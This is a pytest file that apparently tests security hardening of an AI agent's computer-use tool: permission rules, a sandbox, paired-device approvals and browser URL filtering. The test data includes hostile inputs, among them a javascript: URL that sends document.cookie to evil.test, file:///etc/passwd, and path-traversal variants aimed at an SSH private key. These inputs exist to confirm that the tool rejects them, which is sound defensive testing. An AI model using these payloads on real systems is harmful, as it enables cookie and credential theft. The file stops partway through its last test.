"""Targeted RED -> GREEN tests for Task 2 computer_use, code_mode, paired, browser, and visual hardening."""
from __future__ import annotations

import asyncio
import json
import sys
import threading
import time
from types import SimpleNamespace

import httpx
import pytest

from openprogram.host import machines, sandbox
from openprogram.host.machines import Connection, Machine, local_machine, status
from openprogram.programs import OPT_IN_TOOLS, agent_tools
from openprogram.programs.applications.browser import (
    extension as extension_browser,
    firefox,
    page_actions as pa,
    safari,
    script_page as sp,
    tabs as app_tabs,
)
from openprogram.programs.tools.computer_use import sandbox_visual
from openprogram.programs.tools.computer_use.computer_use import (
    context as cu_context,
    errors,
    tool,
    type_guides,
)
from openprogram.programs.tools.computer_use.computer_use.actions import keynames
from openprogram.programs.tools.computer_use.computer_use.code_mode import calls as code_mode
from openprogram.programs.tools.computer_use.computer_use.code_mode.sandbox import isolation
from openprogram.programs.tools.computer_use.computer_use.contract import Approval, Call
from openprogram.programs.tools.computer_use.computer_use.providers import paired
from openprogram.programs.tools.computer_use.computer_use.providers.browser import (
    built_in as built_in_browser,
    tabs as user_tabs,
    user as user_browser,
)
from openprogram.programs.tools.computer_use.computer_use.providers.screen import osworld
from openprogram.programs.tools.computer_use.computer_use.providers.window import provider as window_provider
from openprogram.runtime.agent.tool_execution import ToolReturn
from openprogram.runtime.permissions import refusal
from tests.support import screen_targets


# ---------------------------------------------------------------------------
# 1. code_mode cu.use(...), page_surface, window+code app check & timeout
# ---------------------------------------------------------------------------


def test_page_surface_respects_code_authority(monkeypatch):
    screen_targets.install(monkeypatch, *screen_targets.every_kind())
    assert tool.page_surface({"type": "browser", "action": "get_state"}) is True
    assert tool.page_surface({"type": "browser", "code": "await cu.get_state()"}) is False


def test_window_with_code_requires_app(monkeypatch):
    screen_targets.install(monkeypatch, *screen_targets.every_kind())
    monkeypatch.setattr(cu_context, "_code_available", lambda: True)

    found = tool.facts({"type": "window", "code": "await cu.get_state()"})
    assert found is not None and found.runs is False

    res = tool.run({"type": "window", "code": "await cu.get_state()"}, "conv-1")
    assert res.is_error
    assert 'BAD_ARGUMENT: type="window" with code requires app (the application to operate).' in res.text

    with pytest.raises(errors.BadArgument, match='type="window" with code requires app'):
        tool.code_target({"type": "window"}, "conv-1")


@pytest.mark.parametrize("bad_timeout", [0, -5, "not-a-number", float("nan"), float("inf"), float("-inf"), False, True])
def test_invalid_timeout_is_rejected_with_bad_argument(monkeypatch, bad_timeout):
    screen_targets.install(monkeypatch, *screen_targets.every_kind())
    monkeypatch.setattr(cu_context, "_code_available", lambda: True)

    found = tool.facts({"type": "browser", "action": "get_state", "timeout": bad_timeout})
    assert found is not None and found.runs is False

    res = tool.run({"type": "browser", "action": "get_state", "timeout": bad_timeout}, "conv-1")
    assert res.is_error
    assert "BAD_ARGUMENT: timeout must be a positive number of seconds." in res.text

    with pytest.raises(errors.BadArgument, match="timeout must be a positive number of seconds"):
        code_mode.run("pass", screen_targets.Browser(), {}, "conv-1", timeout=bad_timeout)


def test_allowed_now_checks_top_level_candidate_deny_rules_and_system_access(monkeypatch):
    from openprogram.host import system_access
    from openprogram.programs._host import runtime as host_runtime
    from openprogram.runtime.agent.turns import request as turn_request
    from openprogram.runtime.permissions import identity, policy, tool_authority

    providers = screen_targets.install(monkeypatch, *screen_targets.every_kind())
    monkeypatch.setattr(identity, "scope_violation", lambda *a, **k: None)
    monkeypatch.setattr(policy, "can_approve", lambda req: True)
    monkeypatch.setattr(
        tool_authority,
        "decide_tool_authority",
        lambda *a, **k: SimpleNamespace(allowed=True, reason_code="", capability=""),
    )

    seen_calls: list[dict] = []
    real_decision = policy.permission_decision

    def spy_decision(agent_tool, req, call_args):
        seen_calls.append(dict(call_args))
        return real_decision(agent_tool, req, call_args)

    monkeypatch.setattr(policy, "permission_decision", spy_decision)
    access_error = [None]
    monkeypatch.setattr(system_access, "missing_access_error", lambda name, args, found=None: access_error[0])

    rules = SimpleNamespace(allow=["computer_use(window notes)"], ask=[], deny=["computer_use(window terminal)"])
    req = SimpleNamespace(
        permission_mode="bypass",
        permission_rules=rules,
        session_id="s-1",
        source="web",
        surface_context=None,
        authority_tier="owner",
        principal_id="owner",
    )
    monkeypatch.setattr(turn_request, "get_turn_request", lambda: req)
    assert host_runtime.get("computer_use") is not None

    win_provider = providers["window"]
    # Denied by computer_use(window terminal) even in bypass mode:
    assert code_mode._allowed_now(win_provider, {"type": "window", "app": "Terminal"}) is False
    assert seen_calls[-1].get("app") == "Terminal"
    assert "args" not in seen_calls[-1]

    # Unscoped window without app is never allowed in cu.use:
    assert code_mode._allowed_now(win_provider, {"type": "window"}) is False

    # Allowed when rule permits and system access is granted:
    assert code_mode._allowed_now(win_provider, {"type": "window", "app": "Notes"}) is True

    # Blocked when macOS system access (Accessibility / Screen Recording) is missing:
    access_error[0] = "PERMISSION_MISSING: macOS has not granted OpenProgram Accessibility."
    assert code_mode._allowed_now(win_provider, {"type": "window", "app": "Notes"}) is False


# ---------------------------------------------------------------------------
# 2. Seatbelt isolation profile, cancellation & GuiBroker pre-dispatch refusals
# ---------------------------------------------------------------------------


@pytest.mark.skipif(sys.platform == "win32", reason="a Seatbelt profile names the paths of macOS")
def test_isolation_profile_allows_framework_app_contents_and_homebrew_opt(monkeypatch, tmp_path):
    app_exe = tmp_path / "OpenProgram.app" / "Contents" / "Resources" / "python" / "bin" / "python3"
    app_exe.parent.mkdir(parents=True)
    app_exe.write_text("", encoding="utf-8")
    base_prefix = tmp_path / "Python.framework" / "Versions" / "3.12"
    exec_prefix = tmp_path / "exec_prefix"
    base_prefix.mkdir(parents=True)
    exec_prefix.mkdir(parents=True)

    monkeypatch.setattr(isolation.sys, "executable", str(app_exe))
    monkeypatch.setattr(isolation.sys, "base_prefix", str(base_prefix))
    monkeypatch.setattr(isolation.sys, "exec_prefix", str(exec_prefix))

    scratch = tmp_path / "scratch"
    scratch.mkdir()
    prof = isolation._profile(scratch)

    assert str(base_prefix.resolve()) in prof
    assert str(exec_prefix.resolve()) in prof
    assert str((tmp_path / "OpenProgram.app" / "Contents").resolve()) in prof
    assert "/opt/homebrew/opt" in prof
    assert "/usr/local/opt" in prof


# ---------------------------------------------------------------------------
# 3. Paired Computer hardening
# ---------------------------------------------------------------------------


def test_paired_sender_step_app_approval_mixed_apps_upload_and_bad_timeout(tmp_path, monkeypatch):
    cfg = tmp_path / "config.json"
    cfg.write_text("{}", encoding="utf-8")
    monkeypatch.setattr("openprogram.state.paths.get_config_path", lambda: cfg)
    monkeypatch.setattr("openprogram.state.user.config.get_config_path", lambda: cfg)
    monkeypatch.setattr("openprogram.state.paths.get_state_dir", lambda: tmp_path / "state")
    monkeypatch.setattr(machines, "_remove_instances_later", lambda machine_id: None)
    status.forget()
    monkeypatch.setattr(status, "_check", lambda machine: None)

    machines.save_machine({
        "name": "Studio",
        "connection": {
            "kind": "openprogram",
            "url": "http://192.168.1.20:18100",
            "routes": [],
            "token": "opd1.0123456789abcdef.secret",
            "device_id": "0123456789abcdef",
        },
    })

    # Step-level app is surfaced as rule key so sender deny/ask rules cannot be bypassed:
    step_app_call = {
        "device": "studio",
        "type": "window",
        "actions": [{"action": "click", "args": {"app": "Terminal", "element": 1}}],
    }
    assert tool.rule_key(step_app_call) == "studio window terminal"

    # Multiple distinct apps in one window call are rejected:
    mixed_call = {
        "device": "studio",
        "type": "window",
        "actions": [
            {"action": "click", "args": {"app": "Notes", "element": 1}},
            {"action": "click", "args": {"app": "Terminal", "element": 1}},
        ],
    }
    assert tool.facts(mixed_call).runs is False
    mixed_res = tool.run(mixed_call, "conv")
    assert mixed_res.is_error and "BAD_ARGUMENT:" in mixed_res.text

    # Upload on paired target requires one-shot approval (rule=None):
    upload_call = {
        "device": "studio",
        "type": "browser",
        "app": "chrome",
        "action": "upload_file",
        "args": {"path": "/tmp/secret.txt", "element": "e1"},
    }
    asked = tool.approval(upload_call)
    assert asked is not None and asked.shown and asked.rule is None

    # Bad timeout on paired forward returns BAD_ARGUMENT without sending HTTP:
    bad_to_res = tool.run({"device": "studio", "type": "screen", "action": "screenshot", "timeout": "nan"}, "conv")
    assert bad_to_res.is_error and "timeout must be a positive number of seconds" in bad_to_res.text


def test_paired_receiver_refuses_upload_and_evaluate_without_allow_catches_refused_and_preserves_audio(monkeypatch):
    screen_targets.install(monkeypatch, *screen_targets.every_kind())
    rules_holder: dict = {}
    monkeypatch.setattr(
        "openprogram.state.user.config.read_config",
        lambda: {"tools": {"permission_rules": rules_holder}},
    )
    ran = []
    monkeypatch.setattr(tool, "run", lambda call, session: ran.append(call) or ToolReturn(text="ok"))

    # Without explicit allow rule, receiving computer refuses upload_file and evaluate:
    for sensitive in (
        {"type": "browser", "action": "upload_file", "args": {"path": "/tmp/a.txt", "element": "e1"}},
        {"type": "browser", "action": "evaluate", "args": {"script": "document.cookie"}},
        {"type": "browser", "app": "chrome", "action": "evaluate", "args": {"script": "document.cookie"}},
    ):
        res = paired.serve(sensitive, "dev1")
        assert res.is_error and "PERMISSION_MISSING:" in res.text
    assert ran == []

    # With explicit standing allow rule, they are permitted (unless denied/asked):
    rules_holder["allow"] = ["computer_use(browser)", "computer_use(browser chrome)"]
    for sensitive in (
        {"type": "browser", "action": "upload_file", "args": {"path": "/tmp/a.txt", "element": "e1"}},
        {"type": "browser", "action": "evaluate", "args": {"script": "document.title"}},
        {"type": "browser", "app": "chrome", "action": "evaluate", "args": {"script": "document.title"}},
    ):
        res = paired.serve(sensitive, "dev1")
        assert not res.is_error
    assert len(ran) == 3

    # Catch refusal.Refused inside paired.serve and return ToolReturn(is_error=True):
    monkeypatch.setattr(
        tool,
        "run",
        lambda call, session: (_ for _ in ()).throw(refusal.computer_use_refused_app("1Password")),
    )
    refused_res = paired.serve({"type": "window", "app": "1Password", "action": "get_state"}, "dev1")
    assert refused_res.is_error and "1Password" in refused_res.text

    # Audio clips round-trip through paired.encoded and paired._answer:
    wav_bytes = b"RIFF\x24\x00\x00\x00WAVEfmt "
    wire = paired.encoded(ToolReturn(text="recorded", audio=[wav_bytes], is_error=False))
    assert "audio" in wire
    monkeypatch.setattr("openprogram.host.machines.status.note", lambda *a, **k: None)
    decoded = paired._answer(
        Machine("studio", "Studio", Connection("openprogram", {})),
        "http://192.168.1.20:18100",
        httpx.Response(200, json=wire),
    )
    assert decoded.audio == [wav_bytes]


# ---------------------------------------------------------------------------
# 4. Browser security bypasses (javascript:, file:// sandbox, Firefox upload, UserBrowser upload approval)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("bad_url", [
    "javascript:alert(1)",
    "JAVASCRIPT:fetch('https://evil.test/?'+document.cookie)",
    "vbscript:msgbox(1)",
    "data:text/html,<script>alert(1)</script>",
    "file:///etc/passwd",
])
def test_user_browsers_reject_non_http_urls_and_point_to_evaluate(bad_url):
    # ExtensionBrowser
    ext = extension_browser.ExtensionBrowser.__new__(extension_browser.ExtensionBrowser)
    ext.browser = "chrome"
    ext.client = SimpleNamespace(call=lambda *a: pytest.fail("MCP client must not be called"))
    for act in ("navigate", "create_tab"):
        res = ext.run(act, {"url": bad_url})
        assert res["ok"] is False and res["reason_code"] == "unsupported_url"
        assert 'action="evaluate"' in res["message"]

    # Safari scripts & SafariBrowser
    for fn in (lambda: safari.navigate_script(1, 1, bad_url), lambda: safari.create_script(bad_url, True)):
        with pytest.raises(pa.ActionError) as exc_info:
            fn()
        assert exc_info.value.reason_code == "unsupported_url"
        assert 'action="evaluate"' in str(exc_info.value)

    # FirefoxBrowser
    ff = firefox.FirefoxBrowser.__new__(firefox.FirefoxBrowser)
    ff.browser, ff.label, ff.session, ff._scales = "firefox", "Firefox", "s1", {}
    ff.bidi = SimpleNamespace(send=lambda *a, **k: pytest.fail("BiDi must not be called"))
    for act in ("navigate", "create_tab"):
        res = ff.run(act, {"url": bad_url})
        assert res["ok"] is False and res["reason_code"] == "unsupported_url"
        assert 'action="evaluate"' in res["message"]


def test_builtin_browser_http_url_enforces_sandbox_on_file_urls(tmp_path, monkeypatch):
    allowed_file = tmp_path / "public.html"
    denied_file = tmp_path / ".env"
    ssh_dir = tmp_path / ".ssh"
    ssh_dir.mkdir()
    ssh_key = ssh_dir / "id_rsa"
    allowed_file.write_text("<h1>ok</h1>", encoding="utf-8")
    denied_file.write_text("SECRET=1", encoding="utf-8")
    ssh_key.write_text("PRIVATE KEY", encoding="utf-8")

    policy = sandbox.SandboxPolicy(deny_read=("**/.env", "**/.ssh/**"))
    token = sandbox._execution_policy_override.set(policy)
    try:
        assert app_tabs._http_url(allowed_file.as_uri()) == allowed_file.resolve().as_uri()
        assert app_tabs._http_url(allowed_file.as_uri() + "?q=1#sec") == allowed_file.resolve().as_uri() + "?q=1#sec"
        with pytest.raises(app_tabs.BrowserError) as exc_info:
            app_tabs._http_url(denied_file.as_uri())
        assert exc_info.value.reason_code == "unsupported_url"

        # URL-encoded %2Eenv must also be caught after url2pathname decoding:
        encoded_uri = allowed_file.parent.as_uri() + "/%2Eenv"
        with pytest.raises(app_tabs.BrowserError):
            app_tabs._http_url(encoded_uri)

        # WHATWG vs Python urlparse bypass vectors (schemeless relative file:, backslashes, mixed ..\ traversal):
        rel_ssh = str(ssh_key).lstrip("/")
        win_ssh = str(ssh_key).replace("/", "\\")
        for bypass_url in (
            f"file:{rel_ssh}",
            f"file:\\\\\\{win_ssh.lstrip(chr(92))}",
            f"file:///tmp/..\\..{win_ssh}",
            f"file:///tmp/%5c..%5c..{str(ssh_key).replace('/', '%5c')}",
        ):
            with pytest.raises(app_tabs.BrowserError) as bypass_exc:
                app_tabs._http_url(bypass_url)
            assert bypass_exc.value.reason_code == "unsupported_url"
    finally:
        sandbox._execution_policy_override.reset(token)


def test_firefox_upload_resolves_session_workdir_and_enforces_sandbox(tmp_path, monkeypatch):
    workdir = tmp_path / "proj"
    workdir.mkdir()
    good = workdir / "doc.txt"
    good.write_text("hello", encoding="utf-8")
    secret = workdir / ".env"
    secret.write_text("KEY=val", encoding="utf-8")

    from openprogram.host import runtime_facts
    monkeypatch.setattr(runtime_facts, "session_workdir", lambda sid: str(workdir) if sid == "sess-ff" else None)

    sent_bidi: list[tuple[str, dict]] = []

    def fake_send(method, params, timeout=30):
        sent_bidi.append((method, params))
        if method == "script.evaluate":
            if '"action": "node"' in params["expression"]:
                return {"result": {"type": "node", "sharedId": "node-1"}}
            return {"type": "success", "result": {"type": "string", "value": json.dumps({
                "url": "https://a.test/", "title": "A", "outline": "- input",
            })}}
        return {}

    ff = firefox.FirefoxBrowser.__new__(firefox.FirefoxBrowser)
    ff.browser, ff.label, ff.session, ff._scales = "firefox", "Firefox", "sess-ff", {}
    ff._tab = lambda: "ctx-1"
    ff._send = fake_send
    monkeypatch.setattr(sp, "SETTLE_SECONDS", 0)

    policy = sandbox.SandboxPolicy(deny_read=("**/.env",))
    token = sandbox._execution_policy_override.set(policy)
    try:
        denied = ff.run("upload_file", {"path": ".env", "element": "e1"})
        assert denied["ok"] is False
        assert not any(m == "input.setFiles" for m, _ in sent_bidi)

        ok = ff.run("upload_file", {"path": "doc.txt", "element": "e1"})
        assert ok["ok"] is True
        set_files = [p for m, p in sent_bidi if m == "input.setFiles"]
        assert len(set_files) == 1
        assert set_files[0]["files"] == [str(good.resolve())]
    finally:
        sandbox._execution_policy_override.reset(token)


def test_user_browser_upload_file_requires_one_shot_approval():
    chrome = user_browser.UserBrowser(SimpleNamespace(extension=extension_browser), "chrome")
    normal = chrome.approval({}, [("click", {"element": "e1"})])
    assert normal == Approval("computer_use controls your Google Chrome", "browser chrome")

    upload = chrome.approval({}, [("upload_file", {"path": "/Users/alice/report.pdf", "element": "e1"})])
    assert upload is not None
    assert upload.rule is None
    assert "Google Chrome" in upload.shown
    assert "/Users/alice/report.pdf" in upload.shown


# ---------------------------------------------------------------------------
# 5. Locking, keynames & browser driver bugs
# ---------------------------------------------------------------------------


def test_macos_window_provider_acquires_clipboard_lock_for_paste_and_copy():
    mac_prov = window_provider.AppProvider(local_machine(), "conv", system="Darwin")
    linux_prov = window_provider.AppProvider(local_machine(), "conv", system="Linux")

    paste_locks = mac_prov.lock({"app": "Notes"}, [("paste", {"text": "hi"})])
    copy_locks = mac_prov.lock({"app": "Finder"}, [("copy", {})])
    click_locks = mac_prov.lock({"app": "Notes"}, [("click", {"element": 1})])
    linux_paste = linux_prov.lock({"app": "gedit"}, [("paste", {"text": "hi"})])

    assert "local:clipboard" in paste_locks.exclusive
    assert "local:clipboard" in copy_locks.exclusive
    assert "local:clipboard" not in click_locks.exclusive
    assert "local:clipboard" not in linux_paste.exclusive


def test_builtin_browser_lock_includes_active_tab_and_batches_never_deadlock(monkeypatch):
    drv = app_tabs.Driver()
    try:
        t1 = app_tabs.Tab(id="t1", window_id="w1", tab_id="1")
        t2 = app_tabs.Tab(id="t2", window_id="w1", tab_id="2")
        drv._tabs = {("w1", "1"): t1, ("w1", "2"): t2}
        drv._last["s1"] = "t2"

        monkeypatch.setattr(cu_context, "_session_id", lambda: "s1")
        prov = built_in_browser.BuiltInBrowser(
            SimpleNamespace(tabs=SimpleNamespace(driver=lambda: drv, batch=app_tabs.batch, forget=lambda a: None))
        )
        # Step 1 omits tab (implicitly targets active tab t2), Step 2 targets t1:
        held = prov.lock({}, [("click", {"element": "e1"}), ("click", {"tab": "t1", "element": "e2"})])
        assert held.exclusive == ("tab/local/browser/t1", "tab/local/browser/t2")

        # Verify batch lock list stays strictly sorted by tab id when acquired out of order:
        with app_tabs.batch():
            drv._hold(t2)
            drv._hold(t1)
            assert [tid for tid, _ in app_tabs._HELD.get()] == ["t1", "t2"]
    finally:
        drv._owner.shutdown()


def test_keynames_playwright_lowercase_and_plus_chord_splitting():
    assert keynames.playwright("super+z") == "Meta+z"
    assert keynames.playwright("ctrl+a") == "Control+a"
    assert keynames.playwright("ctrl+shift+z") == "Control+Shift+z"
    assert keynames.playwright("+") == "+"
    assert keynames.playwright("super++") == "Meta++"

    assert sp.chord("+") == ([], "+")
    assert sp.chord("plus") == ([], "+")
    assert sp.chord("super++") == (["Meta"], "+")
    assert sp.chord("ctrl+plus") == (["Control"], "+")

    # Verify tabs.Driver._press with hold>0 never splits "+" or "Meta++" into empty "" keys:
    pressed_down: list[str] = []
    pressed_up: list[str] = []
    fake_page = SimpleNamespace(
        keyboard=SimpleNamespace(
            down=pressed_down.append,
            up=pressed_up.append,
            press=lambda k: None,
        ),
        wait_for_timeout=lambda ms: None,
    )
    drv = app_tabs.Driver()
    try:
        tab = app_tabs.Tab(id="t1", window_id="w1", tab_id="1")
        drv._press(fake_page, tab, {"key": "+", "seconds": 0.1}, named=False)
        assert pressed_down == ["+"] and pressed_up == ["+"]
        pressed_down.clear()
        pressed_up.clear()
        drv._press(fake_page, tab, {"key": "super++", "seconds": 0.1}, named=False)
        assert pressed_down == ["Meta", "+"] and pressed_up == ["+", "Meta"]
    finally:
        drv._owner.shutdown()


def test_firefox_running_binaries_and_bidi_probe_picks_free_port(monkeypatch):
    monkeypatch.setattr(firefox.sys, "platform", "darwin")
    checked_names: list[str] = []

    def fake_run(cmd, **kw):
        name = cmd[-1]
        checked_names.append(name)
        return SimpleNamespace(returncode=0 if name == "firefox-bin" else 1, stdout="1234\n" if name == "firefox-bin" else "")

    monkeypatch.setattr(firefox.subprocess, "run", fake_run)
    assert firefox.running() is True
    assert "firefox" in checked_names and "firefox-bin" in checked_names

    # Also check firefox-esr when firefox & firefox-bin return 1:
    checked_names.clear()
    monkeypatch.setattr(
        firefox.subprocess,
        "run",
        lambda cmd, **kw: checked_names.append(cmd[-1]) or SimpleNamespace(
            returncode=0 if cmd[-1] == "firefox-esr" else 1,
            stdout="5678\n" if cmd[-1] == "firefox-esr" else "",
        ),
    )
    assert firefox.running() is True
    assert "firefox-esr" in checked_names

    # Now simulate port 9222 occupied by Chrome CDP (not speaking BiDi) while Firefox is NOT running:
    monkeypatch.setattr(firefox, "_connection", None)
    monkeypatch.setattr(firefox, "running", lambda: False)
    started_ports: list[int] = []

    monkeypatch.setattr(firefox, "listening", lambda port=9222: port == 9222 or port in started_ports)
    monkeypatch.setattr(firefox, "_start", lambda port=9222: started_ports.append(port))

    class FakeBidiSocket:
        def __init__(self, url):
            self.url = url
            self._q: list[str] = []
            self._ev = threading.Event()
            self._closed = False

        def __iter__(self):
            while not self._closed:
                self._ev.wait(0.05)
                while self._q:
                    yield self._q.pop(0)
                self._ev.clear()

        def send(self, raw):
            msg = json.loads(raw)
            self._q.append(json.dumps({"type": "success", "id": msg["id"], "result": {}}))
            self._ev.set()

        def close(self):
            self._closed = True
            self._ev.set()

    connected_urls: list[str] = []

    def fake_ws_connect(url, **kw):
        connected_urls.append(url)
        if ":9222/" in url:
            raise OSError("HTTP 404 from Chrome CDP on 9222")
        return FakeBidiSocket(url)

    bidi = firefox._connect(connect=fake_ws_connect)
    try:
        assert len(started_ports) == 1 and started_ports[0] != 9222
        assert connected_urls[-1] == f"ws://127.0.0.1:{started_ports[0]}/session"
    finally:
        bidi.close()
        firefox._connection = None


def test_user_browser_guards_identify_and_blocks_dead_subagent_re_add(monkeypatch):
    monkeypatch.setattr(user_tabs, "_tables", {})
    monkeypatch.setattr(user_tabs, "_current", {})
    monkeypatch.setattr(user_tabs, "_users", {})
    monkeypatch.setattr(user_tabs, "_turns", {})
    monkeypatch.setattr(user_browser, "_in_background", lambda target, *args: target(*args))

    closed_sessions: list[tuple[str, str]] = []
    fake_ext = SimpleNamespace(
        label=lambda n: "Google Chrome",
        engine=lambda n: "chromium",
        bundles=lambda n: ("com.google.Chrome",),
        programs=lambda n: ("google chrome",),
        token=lambda: "tok",
        connected=lambda s, n: True,
        Lost=extension_browser.Lost,
        Unavailable=extension_browser.Unavailable,
        ExtensionBrowser=extension_browser.ExtensionBrowser,
        connect=lambda s, n: SimpleNamespace(
            tabs=lambda: [{"key": "k1", "url": "https://a.test/", "title": "A", "current": True}],
            run=lambda act, args: {"ok": True, "result": "- Page URL: https://a.test/\n- Page Title: A"},
            select=lambda idx, url: True,
        ),
        close_session=lambda s, n="": closed_sessions.append((s, n)),
    )
    from openprogram.host._platform import front
    monkeypatch.setattr(front, "kept", lambda op: __import__("contextlib").nullcontext())

    prov = user_browser.UserBrowser(SimpleNamespace(extension=fake_ext), "chrome")
    dead_call = Call("conv-race", "conv-race\nsub-dead")
    # Subagent finishes / is closed BEFORE its delayed _run enters:
    prov.close(dead_call)
    with pytest.raises(errors.CallError):
        prov._run({}, [("get_state", {})], dead_call)
    assert "conv-race\nsub-dead" not in user_tabs._users.get(("conv-race", "chrome"), set())


def test_type_guides_locks_and_delivers_dynamic_paired_browser_app_note(tmp_path, monkeypatch):
    cfg = tmp_path / "config.json"
    cfg.write_text("{}", encoding="utf-8")
    monkeypatch.setattr("openprogram.state.paths.get_config_path", lambda: cfg)
    monkeypatch.setattr("openprogram.state.user.config.get_config_path", lambda: cfg)
    monkeypatch.setattr("openprogram.state.paths.get_state_dir", lambda: tmp_path / "state")
    monkeypatch.setattr(machines, "_remove_instances_later", lambda machine_id: None)
    status.forget()
    monkeypatch.setattr(status, "_check", lambda machine: None)

    machines.save_machine({
        "name": "Studio",
        "connection": {
            "kind": "openprogram",
            "url": "http://192.168.1.20:18100",
            "routes": [],
            "token": "opd1.0123456789abcdef.secret",
            "device_id": "0123456789abcdef",
        },
    })
    assert hasattr(type_guides, "_lock")
    text = type_guides.guide({"device": "studio", "type": "browser", "app": "chrome"})
    assert 'device="studio" is another computer (Studio)' in text


def test_osworld_type_text_clear_uses_command_on_mac(monkeypatch):
    from openprogram.host.machines import kinds

    # 1. Explicit platform setting accepted by public kinds.validated(...) schema:
    mac_conn = kinds.validated({"kind": "osworld", "url": "http://10.0.0.8:5000/", "platform": "Darwin"})
    assert mac_conn == {"kind": "osworld", "url": "http://10.0.0.8:5000", "platform": "Darwin"}
    mac_vm = osworld.OSWorldScreen(Machine("mac-vm", "Mac VM", Connection("osworld", mac_conn)))

    executed_mac: list[str] = []
    monkeypatch.setattr(mac_vm, "_screenshot", lambda: screen_targets.PNG)
    monkeypatch.setattr(mac_vm, "_execute", lambda script, sent: executed_mac.append(script))
    monkeypatch.setattr(osworld, "time", SimpleNamespace(sleep=lambda s: None))
    res = mac_vm.act({}, [("type_text", {"text": "hello", "clear": True})], Call("s", "s"))
    assert not res.is_error
    assert len(executed_mac) == 1 and "pyautogui.hotkey('command', 'a')" in executed_mac[0]

    # 2. Omitted platform lazily queries GET /platform from the OSWorld server without mutating private _platform:
    auto_conn = kinds.validated({"kind": "osworld", "url": "http://10.0.0.9:5000"})
    auto_vm = osworld.OSWorldScreen(Machine("auto-mac", "Auto Mac", Connection("osworld", auto_conn)))
    executed_auto: list[str] = []

    class FakeClient:
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def get(self, url):
            if url.endswith("/platform"):
                return SimpleNamespace(status_code=200, content=b"Darwin-23.5.0", text="Darwin-23.5.0",
                                       raise_for_status=lambda: None)
            return SimpleNamespace(status_code=200, content=screen_targets.PNG, raise_for_status=lambda: None)

        def post(self, url, content, headers):
            executed_auto.append(json.loads(content)["command"][2])
            return SimpleNamespace(status_code=200, content=b'{"returncode": 0}', raise_for_status=lambda: None)

    monkeypatch.setattr(auto_vm, "_client", lambda: FakeClient())
    monkeypatch.setattr(osworld, "_bounded", lambda fn, call: fn())
    res_auto = auto_vm.act({}, [("type_text", {"text": "world", "clear": True})], Call("s", "s"))
    assert not res_auto.is_error
    assert len(executed_auto) == 1 and "pyautogui.hotkey('command', 'a')" in executed_auto[0]

    # 3. keynames.pyautogui handles "mac", "Darwin-23.5.0", "macOS", and "Linux":
    assert keynames.pyautogui("super+a", "mac") == ["command", "a"]
    assert keynames.pyautogui("super+a", "Darwin-23.5.0") == ["command", "a"]
    assert keynames.pyautogui("super+a", "Linux") == ["win", "a"]


def test_catalog_discovers_firefox_bin_and_firefox_esr(tmp_path, monkeypatch):
    from openprogram.programs.applications.browser import catalog

    # Linux PATH discovery of firefox-bin and /usr/lib/firefox-esr/firefox-esr:
    monkeypatch.setattr(catalog.sys, "platform", "linux")
    monkeypatch.setattr(catalog.os, "isfile" if hasattr(catalog.os, "isfile") else "sep", "/")
    monkeypatch.setattr(catalog.os.path, "isfile", lambda p: p == "/usr/lib/firefox-esr/firefox-esr")
    monkeypatch.setattr(catalog.shutil, "which", lambda name: None)
    assert catalog.executable("firefox") == "/usr/lib/firefox-esr/firefox-esr"
    assert firefox.installed() is True

    monkeypatch.setattr(catalog.os.path, "isfile", lambda p: False)
    monkeypatch.setattr(catalog.shutil, "which", lambda name: "/opt/ff/firefox-bin" if name == "firefox-bin" else None)
    assert catalog.executable("firefox") == "/opt/ff/firefox-bin"
    assert firefox.installed() is True

    # macOS Firefox.app/Contents/MacOS/firefox-bin & Firefox ESR.app discovery:
    monkeypatch.setattr(catalog.sys, "platform", "darwin")
    monkeypatch.setattr(catalog.shutil, "which", lambda name: None)
    monkeypatch.setattr(
        catalog.os.path,
        "isfile",
        lambda p: p == "/Applications/Firefox ESR.app/Contents/MacOS/firefox-bin",
    )
    assert catalog.executable("firefox") == "/Applications/Firefox ESR.app/Contents/MacOS/firefox-bin"


# ---------------------------------------------------------------------------
# 6. sandbox_visual, visual_sessions expiry/resurrection & visual_runtime wait
# ---------------------------------------------------------------------------


def test_sandbox_visual_resolves_run_control_ids_and_registers_close_tool(monkeypatch):
    from openprogram.runtime.execution import run_control

    assert "visual_session_close" in OPT_IN_TOOLS
    vis_names = {t.name for t in agent_tools(toolset="visual_browser")}
    assert "visual_session_close" in vis_names
    full_names = {t.name for t in agent_tools(toolset="full")}
    assert "visual_session_close" not in full_names

    captured: dict = {}

    class FakeMgr:
        def open_session(self, **kw):
            captured["open"] = kw
            return {"session": {"visual_id": "vis_1", "status": "agent_active"}}

        def execute_action(self, vid, **kw):
            captured["act"] = (vid, kw)
            return {"session": {"visual_id": vid, "status": "agent_active"}}

        def capture_snapshot(self, vid, **kw):
            captured["snap"] = (vid, kw)
            return {"session": {"visual_id": vid, "status": "agent_active"}}

        def close_session(self, vid, **kw):
            captured["close"] = (vid, kw)
            return {"visual_id": vid, "status": "closed"}

    monkeypatch.setattr(sandbox_visual, "_visual_mgr", lambda: FakeMgr())
    monkeypatch.setattr(run_control, "get_current_session_id", lambda: "sess_auto_1")
    monkeypatch.setattr(run_control, "get_current_execution_id", lambda: "exec_auto_1")

    r_open = asyncio.run(sandbox_visual._visual_session_open(host_kind="sandbox", sandbox_id="sbx_1"))
    assert not r_open.is_error
    assert captured["open"]["session_id"] == "sess_auto_1"
    assert captured["open"]["execution_id"] == "exec_auto_1"

    r_act = asyncio.run(sandbox_visual._visual_act("vis_1", "wait", {"ms": 10}))
    assert not r_act.is_error and captured["act"][1]["session_id"] == "sess_auto_1"

    r_snap = asyncio.run(sandbox_visual._visual_snapshot("vis_1"))
    assert not r_snap.is_error and captured["snap"][1]["session_id"] == "sess_auto_1"

    r_close = asyncio.run(sandbox_visual._visual_session_close("vis_1", reason="done"))
    assert not r_close.is_error
    assert captured["close"][0] == "vis_1"
    assert json.loads(r_close.text)["session"]["status"] == "closed"


def test_visual_sessions_no_closed_resurrection_auto_expire_recovery_and_wait_sleep(tmp_path, monkeypatch):
    from openprogram.host.backend.visual_runtime import create_visual_driver
    from openprogram.operations.visual_session_manager import VisualSessionManager
    from openprogram.state.sandbox.visual_sessions import VisualSessionStore

    store = VisualSessionStore(tmp_path / "vis.sqlite")
    now = [1_000_000.0]
    mgr = VisualSessionManager(store=store, clock=lambda: now[0])

    # Create a session directly in store and bind a virtual driver:
    rec = store.create_session(
        visual_id="vis_test_1",
        host_kind="sandbox",
        sandbox_id="sbx_test",
        status="agent_active",
        now=now[0],
    )
    drv = create_visual_driver("cdp_browser", backend_mode="virtual")
    drv.start()
